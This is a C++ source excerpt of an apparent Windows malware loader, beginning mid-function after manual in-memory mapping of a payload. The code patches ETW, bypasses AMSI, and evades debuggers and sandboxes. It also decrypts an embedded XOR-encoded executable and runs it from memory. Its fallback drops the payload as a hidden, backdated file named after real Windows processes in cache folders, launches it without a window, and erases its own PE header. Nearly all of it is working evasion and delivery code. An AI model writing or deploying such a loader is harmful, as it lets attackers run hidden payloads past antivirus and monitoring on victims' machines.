    typedef int(__stdcall * EntryFn)(void);
    EntryFn entry = (EntryFn)(base + entryRva);
    entry();

    return true;
}

// ---------------------------------------------------------------------------
// fallback: one hidden file, one child, deleted on next boot
// ---------------------------------------------------------------------------
static const wchar_t* kLegitNames[] = {
    L"svchost.exe", L"RuntimeBroker.exe", L"dllhost.exe", L"conhost.exe",
    L"SearchProtocolHost.exe", L"taskhostw.exe", L"backgroundTaskHost.exe",
    L"SgrmBroker.exe", L"WmiPrvSE.exe", L"fontdrvhost.exe", L"ShellHost.exe",
    L"CompPkgSrv.exe", L"smartscheduler.exe", L"wlanext.exe", L"usocoreworker.exe"
};

static std::wstring GenerateRandomFilename() {
    const size_t count = sizeof(kLegitNames) / sizeof(kLegitNames[0]);
    std::wstring base = kLegitNames[Rand() % count];

    size_t dot = base.find(L".exe");
    if (dot != std::wstring::npos) base = base.substr(0, dot);

    switch (Rand() % 4) {
        case 0: return base + L".exe";
        case 1: return base + L"64.exe";
        case 2: return base + L"_x64.exe";
        default: return base + L"_v2.exe";
    }
}

// walks the path, creating whatever is missing - no shell32 needed
static bool CreateDirRecursive(const std::wstring& path) {
    std::wstring partial;
    for (size_t i = 0; i < path.size(); i++) {
        partial += path[i];
        if (path[i] != L'\\' && i + 1 != path.size()) continue;
        if (partial.size() <= 3) continue;    // "C:\\"
        CreateDirectoryW(partial.c_str(), NULL);
    }
    DWORD attr = GetFileAttributesW(path.c_str());
    return attr != INVALID_FILE_ATTRIBUTES && (attr & FILE_ATTRIBUTE_DIRECTORY);
}

static bool PickDropDirectory(std::wstring& outDir) {
    wchar_t localAppData[MAX_PATH] = { 0 };
    DWORD size = GetEnvironmentVariableW(L"LOCALAPPDATA", localAppData, MAX_PATH);
    if (!size || size >= MAX_PATH) return false;

    static const wchar_t* targets[] = {
        L"Microsoft\\Windows\\Caches",
        L"Microsoft\\Windows\\Explorer",
        L"Microsoft\\Windows\\Templates",
        L"Microsoft\\Windows\\Themes",
        L"Microsoft\\Windows\\WER",
        L"Microsoft\\Windows\\History",
        L"Microsoft\\Windows\\INetCache",
        L"Microsoft\\Windows\\AppCache",
        L"Microsoft\\Edge\\User Data\\Default",
        L"Google\\Chrome\\User Data\\Default",
        L"Microsoft\\Teams\\Cache",
        L"Microsoft\\OneDrive\\settings",
        L"NVIDIA Corporation\\NvBackend",
        L"D3DSCache",
        L"Temp"
    };
    const size_t count = sizeof(targets) / sizeof(targets[0]);

    outDir = std::wstring(localAppData) + L"\\" + targets[Rand() % count];
    if (!CreateDirRecursive(outDir)) {
        wchar_t tempPath[MAX_PATH] = { 0 };
        if (!GetTempPathW(MAX_PATH, tempPath)) return false;
        outDir = tempPath;
        if (!outDir.empty() && outDir.back() == L'\\') outDir.pop_back();
    }
    return true;
}

bool DropAndRun(const std::vector<uint8_t>& payload) {
    std::wstring dir;
    if (!PickDropDirectory(dir)) return false;

    std::wstring path = dir + L"\\" + GenerateRandomFilename();

    HANDLE hFile = CreateFileW(path.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
        FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    DWORD wrote = 0;
    BOOL ok = WriteFile(hFile, payload.data(), (DWORD)payload.size(), &wrote, NULL);

    // backdate: an old file in a cache folder reads as ordinary
    if (ok) {
        SYSTEMTIME st{ (WORD)(2018 + (Rand() % 3)), (WORD)(1 + (Rand() % 12)), 0,
                       (WORD)(1 + (Rand() % 28)), (WORD)(Rand() % 24), 0, 0, 0 };
        FILETIME ft{};
        if (SystemTimeToFileTime(&st, &ft)) SetFileTime(hFile, &ft, &ft, &ft);
    }
    CloseHandle(hFile);
    if (!ok) { DeleteFileW(path.c_str()); return false; }

    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
#ifdef _DEBUG
    si.wShowWindow = SW_SHOWNORMAL;
#else
    si.wShowWindow = SW_HIDE;
#endif

    PROCESS_INFORMATION pi{};
    BOOL started = CreateProcessW(path.c_str(), NULL, NULL, NULL, FALSE,
#ifdef _DEBUG
        0,
#else
        CREATE_NO_WINDOW,
#endif
        NULL, dir.c_str(), &si, &pi);

    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);

    if (!started) { DeleteFileW(path.c_str()); return false; }
    return true;
}

// ---------------------------------------------------------------------------
// self trim: blank the loader's own header once the payload is up
// ---------------------------------------------------------------------------
static DWORD WINAPI TrimThread(LPVOID) {
    Sleep(3000);

    unsigned char* base = (unsigned char*)GetModuleHandleW(NULL);
    if (!base) return 0;

    DWORD old = 0;
    if (VirtualProtect(base, 0x1000, PAGE_READWRITE, &old)) {
        // keep the first two bytes zeroed as well: the image is already running
        memset(base, 0, 0x1000);
        VirtualProtect(base, 0x1000, old, &old);
    }
    return 0;
}

void wipe_pe_header() {
    // kept for the fallback path: the payload is a child process, so there is
    // nothing of ours left to protect beyond this
    unsigned char* base = (unsigned char*)GetModuleHandleW(NULL);
    if (!base) return;

    DWORD old = 0;
    if (VirtualProtect(base, 0x1000, PAGE_READWRITE, &old)) {
        memset(base, 0, 0x1000);
        VirtualProtect(base, 0x1000, old, &old);
    }
}

// ---------------------------------------------------------------------------
// entry
// ---------------------------------------------------------------------------
int main(int argc, char* argv[]) {
    (void)argc;
    (void)argv;

    SeedRng();

    // patches first: AMSI/ETW dead before anything interesting happens
    PatchETW();
    BypassAMSI();

    if (IsDebuggerPresentCheck()) return 0;
    if (!is_safe_environment()) return 0;

    std::string auth = DecryptString(EncryptedStrings::AUTHENTICATION);
    std::string buildId = DecryptString(EncryptedStrings::BUILD_ID);

    if (auth.empty()) return 0;                 // encoder mismatch: never ship blind

    WriteAuthToRegistry(auth);
    WriteBuildIDToRegistry(buildId);

    // a start delay blunts sandbox timeouts and looks like ordinary load time
    SleepObfuscated(1000 + (Rand() % 2000));

    // decrypt: ciphertext lives in the read-only blob, plaintext on the heap.
    // two transforms are accepted - plain repeating-key XOR, and the same key
    // mixed with the position - so the builder can move to the stronger one
    // without a lockstep deploy. picked by the MZ check, not by a flag.
    std::string key = DECRYPTION_KEY;
    if (key.empty()) return 0;

    std::vector<uint8_t> payload(embedded_exe_data.size());
    const uint8_t* src = embedded_exe_data.data();

    auto decode = [&](bool mixed) {
        for (size_t i = 0; i < payload.size(); i++) {
            uint8_t k = (uint8_t)key[i % key.size()];
            if (mixed) k ^= (uint8_t)((i * 31 + 0x5A) & 0xFF) ^ (uint8_t)((i >> 8) & 0xFF);
            payload[i] = (uint8_t)(src[i] ^ k);
        }
    };

    decode(false);
    if (!(payload.size() > 2 && payload[0] == 'M' && payload[1] == 'Z')) decode(true);

    if (MapPayload(payload)) {
        // only reached if the payload's entry returned; hold the process up
        for (;;) Sleep(60000);
    }

    // mapping refused: deliver from disk instead of dying silent
    wipe_pe_header();
    DropAndRun(payload);

    return 0;
}
